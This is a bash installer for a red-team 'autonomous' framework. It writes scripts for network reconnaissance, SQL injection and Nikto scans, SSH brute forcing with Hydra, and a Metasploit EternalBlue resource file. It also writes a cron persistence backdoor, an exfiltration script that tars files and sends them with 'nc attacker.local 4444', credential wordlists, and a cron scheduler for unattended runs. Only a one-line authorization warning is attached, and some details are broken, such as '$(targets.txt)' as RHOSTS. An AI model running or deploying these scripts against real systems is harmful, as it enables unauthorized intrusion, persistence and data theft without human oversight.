#!/bin/bash

################################################################################
# ZENTHRALIX LAB - RED TEAM AUTONOMOUS SETUP
# Konfigurasi otomatis untuk Red Team operations
################################################################################

set -e

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

LAB_PATH="/media/zenthralix/zenthralix-lab"
RED_TEAM_DIR="${LAB_PATH}/red-team"
CONFIG_DIR="${LAB_PATH}/config"

header() {
    echo -e "${BLUE}╔═══════════════════════════════════════════════════════════╗${NC}"
    echo -e "${BLUE}║${NC} $1"
    echo -e "${BLUE}╚═══════════════════════════════════════════════════════════╝${NC}"
}

info() {
    echo -e "${GREEN}[✓]${NC} $1"
}

header "RED TEAM AUTONOMOUS SETUP"

mkdir -p "$RED_TEAM_DIR"

# Create red team automation scripts
info "Creating red team automation framework..."

# 1. Reconnaissance automation
cat > "${RED_TEAM_DIR}/01_recon.sh" << 'EOF'
#!/bin/bash
# Red Team Reconnaissance Automation

TARGETS_FILE="targets.txt"
RECON_OUTPUT="recon_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$RECON_OUTPUT"

echo "[*] Starting reconnaissance on targets from $TARGETS_FILE"

while IFS= read -r target; do
    [ -z "$target" ] && continue
    
    echo "[*] Scanning $target..."
    mkdir -p "$RECON_OUTPUT/$target"
    
    # Nmap scan
    nmap -sV -sC -O --script discovery "$target" -oX "$RECON_OUTPUT/$target/nmap.xml" 2>/dev/null || true
    
    # DNS enumeration
    dig +short "$target" > "$RECON_OUTPUT/$target/dns.txt" 2>/dev/null || true
    
    # WHOIS
    whois "$target" > "$RECON_OUTPUT/$target/whois.txt" 2>/dev/null || true
    
done < "$TARGETS_FILE"

echo "[*] Reconnaissance complete: $RECON_OUTPUT"
EOF

# 2. Exploitation framework
cat > "${RED_TEAM_DIR}/02_exploit.sh" << 'EOF'
#!/bin/bash
# Red Team Exploitation Framework

EXPLOIT_TARGET="$1"
EXPLOIT_TYPE="$2"

if [ -z "$EXPLOIT_TARGET" ] || [ -z "$EXPLOIT_TYPE" ]; then
    echo "Usage: $0 <target> <type>"
    echo "Types: web, network, creds, priv-esc"
    exit 1
fi

EXPLOIT_DIR="exploits_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$EXPLOIT_DIR"

case "$EXPLOIT_TYPE" in
    web)
        echo "[*] Web exploitation on $EXPLOIT_TARGET"
        # SQLmap
        sqlmap -u "http://$EXPLOIT_TARGET" --batch --crawl=2 -o "$EXPLOIT_DIR/sqlmap.txt" 2>/dev/null || true
        # Nikto
        nikto -h "http://$EXPLOIT_TARGET" -o "$EXPLOIT_DIR/nikto.html" 2>/dev/null || true
        ;;
    network)
        echo "[*] Network exploitation on $EXPLOIT_TARGET"
        # Metasploit
        msfconsole -r "${RED_TEAM_DIR}/metasploit_scripts/network.rc" -o "$EXPLOIT_DIR/msf.log" 2>/dev/null || true
        ;;
    creds)
        echo "[*] Credential testing on $EXPLOIT_TARGET"
        # Hydra
        hydra -L /usr/share/wordlists/common_users.txt -P /usr/share/wordlists/common_passwords.txt \
            "$EXPLOIT_TARGET" ssh -o "$EXPLOIT_DIR/hydra.txt" 2>/dev/null || true
        ;;
    priv-esc)
        echo "[*] Privilege escalation on $EXPLOIT_TARGET"
        # LinEnum
        ./linenum.sh -s > "$EXPLOIT_DIR/linenum.txt" 2>/dev/null || true
        ;;
esac

echo "[*] Exploitation results saved to: $EXPLOIT_DIR"
EOF

# 3. Post-exploitation automation
cat > "${RED_TEAM_DIR}/03_post_exploit.sh" << 'EOF'
#!/bin/bash
# Red Team Post-Exploitation

TARGET="$1"

if [ -z "$TARGET" ]; then
    echo "Usage: $0 <target>"
    exit 1
fi

POST_DIR="post_exploit_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$POST_DIR"

echo "[*] Post-exploitation on $TARGET"

# SSH access persistence
echo "[*] Setting up SSH persistence..."
ssh-keygen -t ed25519 -f "$POST_DIR/persistence_key" -N "" -C "red-team-persistence" 2>/dev/null || true

# Backdoor scripts
cat > "$POST_DIR/backdoor.sh" << 'BACKDOOR'
#!/bin/bash
# Persistence backdoor
(crontab -l 2>/dev/null; echo "*/15 * * * * /tmp/.persist.sh") | crontab - 2>/dev/null || true
BACKDOOR

chmod +x "$POST_DIR/backdoor.sh"

# Data exfiltration framework
cat > "$POST_DIR/exfil.sh" << 'EXFIL'
#!/bin/bash
# Data exfiltration
EXFIL_DIR="${1:-.}"
tar czf - "$EXFIL_DIR" 2>/dev/null | nc attacker.local 4444
EXFIL

chmod +x "$POST_DIR/exfil.sh"

echo "[*] Post-exploitation framework ready in: $POST_DIR"
EOF

# 4. Report generation
cat > "${RED_TEAM_DIR}/04_report.sh" << 'EOF'
#!/bin/bash
# Generate red team report

REPORT_DATE=$(date +%Y%m%d_%H%M%S)
REPORT_FILE="red_team_report_${REPORT_DATE}.md"

cat > "$REPORT_FILE" << 'REPORT'
# Red Team Engagement Report

## Executive Summary
- **Date:** $(date)
- **Duration:** 
- **Status:** In Progress

## Findings

### Critical
- [ ] Critical vulnerability 1
- [ ] Critical vulnerability 2

### High
- [ ] High risk finding 1
- [ ] High risk finding 2

### Medium
- [ ] Medium risk finding 1

## Recommendations

### Immediate Actions
1. Patch critical vulnerabilities
2. Reset compromised credentials
3. Review access logs

### Long-term Actions
1. Implement WAF
2. Enhance monitoring
3. Security awareness training

## Appendix
- Nmap results: recon_*/nmap.xml
- Exploitation logs: exploits_*/
- Post-exploitation evidence: post_exploit_*/

REPORT

echo "[*] Report generated: $REPORT_FILE"
EOF

# 5. Autonomous scheduler
cat > "${RED_TEAM_DIR}/scheduler.sh" << 'EOF'
#!/bin/bash
# Red Team Autonomous Scheduler
# Runs periodically without manual intervention

LOG_FILE="${RED_TEAM_DIR}/red_team.log"

log_action() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $1" >> "$LOG_FILE"
}

log_action "=== RED TEAM SCHEDULER START ==="

# Read targets if exists
if [ -f "targets.txt" ]; then
    log_action "Running reconnaissance..."
    # ./01_recon.sh >> "$LOG_FILE" 2>&1 || true
    
    # Run exploitation on found vulnerabilities
    log_action "Checking for opportunities..."
    # ./02_exploit.sh target_ip web >> "$LOG_FILE" 2>&1 || true
fi

# Generate status report
if [ -f "post_exploit_status.txt" ]; then
    log_action "Maintaining persistence..."
    # ./03_post_exploit.sh target >> "$LOG_FILE" 2>&1 || true
fi

log_action "=== RED TEAM SCHEDULER END ==="
EOF

chmod +x "${RED_TEAM_DIR}"/*.sh

info "Red team scripts created"

# Create metasploit resource scripts
info "Creating Metasploit automation..."
mkdir -p "${RED_TEAM_DIR}/metasploit_scripts"

cat > "${RED_TEAM_DIR}/metasploit_scripts/network.rc" << 'EOF'
# Metasploit Network Exploitation Script
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS $(targets.txt)
set LHOST 0.0.0.0
set LPORT 4444
run
EOF

info "Metasploit scripts created"

# Create wordlists
info "Preparing wordlists..."
mkdir -p "${RED_TEAM_DIR}/wordlists"

cat > "${RED_TEAM_DIR}/wordlists/common_users.txt" << 'EOF'
root
admin
administrator
test
guest
user
deploy
jenkins
docker
ubuntu
centos
EOF

cat > "${RED_TEAM_DIR}/wordlists/common_passwords.txt" << 'EOF'
password
123456
admin123
P@ssw0rd
letmein
welcome
qwerty
12345678
admin
EOF

info "Wordlists created"

# Create red team playbook
info "Creating red team playbook..."

cat > "${RED_TEAM_DIR}/PLAYBOOK.md" << 'EOF'
# Red Team Operations Playbook

## Quick Start

### 1. Define Targets
```bash
cat > targets.txt << 'TARGETS'
192.168.1.10
192.168.1.20
example.com
TARGETS
```

### 2. Run Reconnaissance
```bash
./01_recon.sh
```

### 3. Execute Exploitation
```bash
./02_exploit.sh 192.168.1.10 web
```

### 4. Post-Exploitation
```bash
./03_post_exploit.sh 192.168.1.10
```

### 5. Generate Report
```bash
./04_report.sh
```

## Autonomous Mode

Enable scheduler for continuous operations:

```bash
# Add to crontab
*/30 * * * * /media/zenthralix/zenthralix-lab/red-team/scheduler.sh

crontab -e
```

## Tools Available

- **Nmap** - Network reconnaissance
- **Metasploit** - Exploitation framework
- **SQLmap** - SQL injection
- **Nikto** - Web scanner
- **Hydra** - Password brute forcing
- **Burp Suite** - Web testing

## Security Considerations

⚠️ **WARNING**: These tools are for authorized testing only!

- Always have written authorization
- Document all findings
- Maintain operational security
- Follow rules of engagement
- Report findings responsibly

## Support

Contact: red-team@zenthralix-lab.local
EOF

info "Playbook created"

# Summary
echo ""
header "RED TEAM SETUP COMPLETE"
echo ""
echo "Location: $RED_TEAM_DIR"
echo ""
echo "Next Steps:"
echo "  1. Define targets: echo '192.168.1.x' >> targets.txt"
echo "  2. Run recon: ./01_recon.sh"
echo "  3. Execute exploits: ./02_exploit.sh <target> <type>"
echo "  4. Post-exploit: ./03_post_exploit.sh <target>"
echo "  5. Enable scheduler: Add to crontab"
echo ""
echo "Commands:"
ls -1 "${RED_TEAM_DIR}"/*.sh | while read f; do
    echo "  - $(basename $f)"
done
echo ""
